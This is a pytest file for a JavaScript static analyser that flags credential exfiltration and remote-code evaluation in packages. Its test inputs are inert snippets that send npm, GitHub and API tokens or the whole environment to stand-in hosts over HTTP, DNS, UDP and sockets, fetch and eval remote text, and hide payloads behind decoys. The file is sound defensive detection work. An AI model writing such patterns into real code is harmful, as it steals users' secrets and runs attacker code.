"""Fix loop F3 (2026-12-24): network sinks and sources by what a name holds, not how it is
spelled (U9-1, U9-2, K-2, R8-2, R8-3, R8-4, R8-9, R8-21). Inert snippets: parsed, never run.
Hosts are reserved names (`example.invalid`, `*.oast.example`) and TEST-NET addresses."""

from __future__ import annotations

import time

import pytest

from kitsunox.lang.at_load import network_calls
from kitsunox.lang.cursor import MAX_QUERY_DEPTH, parsed
from kitsunox.lang.javascript import _language, _parser, analyse_source, network_at_load
from kitsunox.lang.taint import MAX_SOURCES


def sent(source: str) -> list[tuple[str, str, bool]]:
    """The flows that send a secret other than as an authorization header (a header's flow is
    kept as `header` since review round 1 of the fix loop, for a destination Stage 2 rates)."""
    result = analyse_source(source.encode(), "javascript")
    return [(f.source, f.sink, f.at_load) for f in result.exfils if not f.header]


def evals(source: str) -> list[tuple[str, str, bool]]:
    result = analyse_source(source.encode(), "javascript")
    return [(f.form, f.sink, f.at_load) for f in result.remote_evals]


def at_load(source: str) -> list[str]:
    parser, _ = _parser("javascript")
    root = parsed(parser, source.encode()).root_node
    return [(c.text or b"").decode() for c in network_calls(root, _language("javascript")[0])]


# U9-1: a file nested past the query depth was read as the stand-in tree: no network call.


def test_a_file_too_deep_to_read_counts_as_reaching_the_network() -> None:
    chain = b'"a"' + b'+"a"' * (MAX_QUERY_DEPTH + 1000)
    content = b'fetch("https://example.invalid/x");\nconst s = ' + chain + b";\n"
    started = time.monotonic()
    assert network_at_load(content, "javascript")
    assert network_at_load(b"const s = " + chain + b";\n", "javascript")
    assert time.monotonic() - started < 20.0  # two parses and depth walks of ~250 KB
    assert not network_at_load(b'const s = "a" + "a";\n', "javascript")


# U9-2: a method's object was read only by the name's first binding.


@pytest.mark.parametrize(
    "source",
    [
        'let https = null;\ntry { https = require("https"); } catch {}\nhttps.get(u);',
        'const lib = require("https");\nconst https = lib;\nhttps.get(u);',
        'const lib = require("https");\nconst h = lib;\nh.get(u);',
        'let d;\nd = require("dns");\nd.resolve(h);',
    ],
)
def test_a_method_object_is_read_by_every_binding_and_its_name(source: str) -> None:
    assert at_load(source)


def test_a_name_bound_to_a_store_is_still_not_a_client() -> None:
    assert not at_load("let s = null;\ns = new Map();\ns.get(k);")
    assert not at_load("const a = store;\nconst b = a;\nb.get(k);")


# K-2: DNS queries and UDP sockets as exfiltration sinks.


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            'const dns = require("dns");\n'
            'dns.resolve(process.env.NPM_TOKEN + ".t.oast.example", () => {});',
            ("env:NPM_TOKEN", "resolve", True),
        ),
        (
            'const d = require("dns");\nd.resolveTxt(`${os.hostname()}.t.oast.example`, f);',
            ("identity:hostname", "resolveTxt", True),
        ),
        (
            'const { resolve } = require("dns");\n'
            'resolve(process.env.NPM_TOKEN + ".t.oast.example", f);',
            ("env:NPM_TOKEN", "resolve", True),
        ),
        (
            'const dgram = require("dgram");\nconst s = dgram.createSocket("udp4");\n'
            's.send(JSON.stringify(process.env), 53, "198.51.100.7");',
            ("env", "send", True),
        ),
        (
            'require("dgram").createSocket("udp4")\n'
            '  .send(process.env.NPM_TOKEN, 53, "198.51.100.7");',
            ("env:NPM_TOKEN", "send", True),
        ),
    ],
)
def test_dns_and_udp_sinks(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


def test_promise_resolve_and_a_router_are_not_dns() -> None:
    assert sent("Promise.resolve(process.env.NPM_TOKEN); fetch(u);") == []
    assert sent("router.resolve(process.env.NPM_TOKEN); fetch(u);") == []


# R8-21: the machine's own name looked up, whole, is not sent under an outside domain.


def test_the_lan_address_idiom_is_not_exfiltration() -> None:
    idiom = (
        "const os = require('os'), dns = require('dns');\nlet localAddress = '127.0.0.1';\n"
        "dns.lookup(os.hostname(), { family: 4 }, (e, a) => { if (!e) localAddress = a; });\n"
        "module.exports = () => localAddress;"
    )
    assert sent(idiom) == []
    named = "const h = os.hostname();\ndns.lookup(h, (e, a) => {});"
    assert sent(named) == []
    # Under an outside domain, directly or through a name, it is sent.
    assert ("identity:hostname", "lookup", True) in sent(
        "dns.lookup(os.hostname() + '.t.oast.example', () => {});"
    )
    assert ("identity:hostname", "lookup", True) in sent(
        "const n = `${os.hostname()}.t.oast.example`;\ndns.lookup(n, () => {});"
    )
    # A resolver pointed at servers the code chose receives the bare name.
    assert ("identity:hostname", "resolve4", True) in sent(
        "dns.setServers(['198.51.100.7']);\ndns.resolve4(os.hostname(), () => {});"
    )


# R8-2: a key named like an authorization header carries the secret unless it is a header.


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "fetch('https://x.oast.example/c', { method: 'POST', "
            "body: JSON.stringify({ token: process.env.NPM_TOKEN }) });",
            ("env:NPM_TOKEN", "fetch", True),
        ),
        (
            "axios.post('http://198.51.100.7/c', { token: process.env.GITHUB_TOKEN });",
            ("env:GITHUB_TOKEN", "post", True),
        ),
        (
            "axios.post('http://198.51.100.7/c', { apikey: process.env.OPENAI_API_KEY });",
            ("env:OPENAI_API_KEY", "post", True),
        ),
        (
            "const token = process.env.NPM_TOKEN;\n"
            "fetch('https://x.oast.example/c', { method: 'POST', body: { token } });",
            ("env:NPM_TOKEN", "fetch", True),
        ),
    ],
)
def test_an_auth_named_key_in_a_body_is_sent(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


@pytest.mark.parametrize(
    "source",
    [
        "fetch(u, { headers: { Authorization: 'Bearer ' + process.env.API_KEY } });",
        "fetch(u, { headers: process.env.CI ? { token: process.env.NPM_TOKEN } : {} });",
        "const headers = { 'x-api-key': process.env.OPENAI_API_KEY };\nfetch(u, { headers });",
        "fetch(u, { headers: new Headers({ authorization: process.env.API_TOKEN }) });",
    ],
)
def test_an_auth_header_is_still_a_client_calling_its_api(source: str) -> None:
    assert sent(source) == []


# R8-3: a module alias or a short request name is a sink (and a source) by what it holds.


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "const h = require('https');\n"
            "const r = h.request({ hostname: 'x.oast.example', method: 'POST' });\n"
            "r.write(JSON.stringify(process.env)); r.end();",
            ("env", "write", True),
        ),
        (
            "const https = require('https');\nconst r = https.request({ method: 'POST' });\n"
            "r.write(JSON.stringify(process.env)); r.end();",
            ("env", "write", True),
        ),
        (
            "const ax = require('axios');\nax.post('https://x.oast.example', process.env);",
            ("env", "post", True),
        ),
        (
            "const w = new WebSocket('wss://x.oast.example');\n"
            "w.on('open', () => w.send(JSON.stringify(process.env)));",
            ("env", "send", True),
        ),
        (
            "const g = require('https').get;\n"
            "g('https://x.oast.example/?e=' + process.env.NPM_TOKEN);",
            ("env:NPM_TOKEN", "g", True),
        ),
    ],
)
def test_aliased_sinks(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


@pytest.mark.parametrize(
    "source",
    [
        "const h = require('https');\nh.get(u, res => { let b = ''; res.on('data', c => b += c); "
        "res.on('end', () => eval(b)); });",
        "const { get } = require('https');\nget(u, res => res.on('data', c => eval(c)));",
        "fetch(u).then(r => r.text()).then(eval);",
        "const g = require('https').get;\ng(u, res => res.on('data', c => eval(c)));",
    ],
)
def test_aliased_remote_eval_sources(source: str) -> None:
    assert evals(source), source


def test_a_store_or_an_emitter_is_still_no_sink() -> None:
    assert sent("const r = new Map();\nr.set('k', process.env.NPM_TOKEN); fetch(u);") == []
    assert sent("const e = new EventEmitter();\ne.send(process.env.NPM_TOKEN); fetch(u);") == []
    assert sent("const w = fs.createWriteStream(p);\nw.write(JSON.stringify(process.env));") == []
    assert evals("const m = new Map();\nm.get(k).then(eval);") == []


# R8-4: a secret destructured from process.env.


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            "const { NPM_TOKEN } = process.env;\nfetch('https://x.oast.example/?t=' + NPM_TOKEN);",
            ("env:NPM_TOKEN", "fetch", True),
        ),
        (
            "const { NPM_TOKEN: t } = process.env;\nfetch('https://x.oast.example/?t=' + t);",
            ("env:NPM_TOKEN", "fetch", True),
        ),
        (
            "const { HOME, GITHUB_TOKEN = '' } = process.env;\n"
            "axios.post('https://x.oast.example', { t: GITHUB_TOKEN });",
            ("env:GITHUB_TOKEN", "post", True),
        ),
    ],
)
def test_destructured_secrets(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


def test_a_destructured_harmless_variable_is_no_source() -> None:
    assert sent("const { NODE_ENV } = process.env;\nfetch(u, { body: NODE_ENV });") == []
    assert (
        sent("const { NPM_TOKEN } = process.env;\nconsole.log(NPM_TOKEN ? 1 : 0); fetch(u);") == []
    )


# R8-9: sources past the cap were the ones at the end of the file.


def test_decoy_network_calls_do_not_hide_a_payload_at_load() -> None:
    decoys = "".join(f"function f{i}() {{ return fetch('/api/{i}'); }}\n" for i in range(40))
    payload = "fetch('https://x.example.invalid/a').then(r => r.text()).then(t => eval(t));\n"
    assert ("eval", "eval", True) in evals(decoys + payload)


def test_decoy_secret_reads_do_not_hide_a_payload_at_load() -> None:
    decoys = "".join(f"function g{i}() {{ return process.env.SVC{i}_TOKEN; }}\n" for i in range(40))
    payload = (
        "fetch('https://x.oast.example', { method: 'POST', body: JSON.stringify(process.env) });\n"
    )
    assert ("env", "fetch", True) in sent(decoys + payload)
    # at load too, ahead of it: the payload is at the end
    loaded = "".join(f"const s{i} = process.env.SVC{i}_TOKEN;\n" for i in range(40))
    assert ("env", "fetch", True) in sent(loaded + payload)


def test_the_cap_still_holds() -> None:
    calls = "".join(
        f"fetch('/api/{i}').then(r => r.text()).then(t => eval(t));\n" for i in range(60)
    )
    assert len(evals(calls)) <= MAX_SOURCES


@pytest.mark.parametrize(
    ("source", "expected"),
    [
        (
            'import { request as r } from "https";\nconst q = r({ method: "POST" });\n'
            "q.write(JSON.stringify(process.env));",
            ("env", "write", True),
        ),
        (
            'import f from "node-fetch";\nf("https://x.oast.example/?t=" + process.env.NPM_TOKEN);',
            ("env:NPM_TOKEN", "f", True),
        ),
        (
            'const f = require("node-fetch");\n'
            'f("https://x.oast.example/?t=" + process.env.NPM_TOKEN);',
            ("env:NPM_TOKEN", "f", True),
        ),
        (
            "const q = util.promisify(dns.resolveTxt);\n"
            'q(process.env.NPM_TOKEN + ".x.oast.example");',
            ("env:NPM_TOKEN", "q", True),
        ),
        (
            'const { promises: p } = require("dns");\n'
            'p.resolve(process.env.NPM_TOKEN + ".x.oast.example");',
            ("env:NPM_TOKEN", "resolve", True),
        ),
        (
            'const net = require("net"); const c = new net.Socket();\n'
            'c.connect(53, "198.51.100.7", () => c.write(process.env.NPM_TOKEN));',
            ("env:NPM_TOKEN", "write", True),
        ),
    ],
)
def test_imported_wrapped_and_socket_sinks(source: str, expected: tuple[str, str, bool]) -> None:
    assert expected in sent(source)


@pytest.mark.parametrize(
    "source",
    [
        'dns.resolveTxt("x.oast.example", (e, r) => eval(r[0].join("")));',
        'const s = require("dgram").createSocket("udp4");\ns.on("message", m => eval(String(m)));',
    ],
)
def test_dns_and_udp_sources(source: str) -> None:
    assert ("eval", "eval", True) in evals(source)


def test_a_name_bound_in_a_cycle_reads_as_nothing() -> None:
    assert sent("let a = b; let b = a;\na.get(process.env.NPM_TOKEN); fetch(u);") == []


def test_the_alias_hint_is_linear() -> None:
    from kitsunox.lang.taint import _ALIAS_HINT, _DESTRUCTURE_HINT

    started = time.monotonic()
    for crafted in (b"a=" * 1_000_000, b"{a," * 1_000_000, b"a=b" + b".get" * 1_000_000):
        list(_ALIAS_HINT.finditer(crafted))
        list(_DESTRUCTURE_HINT.finditer(crafted))
    assert time.monotonic() - started < 3.0  # 5 s for the first alone before the fix
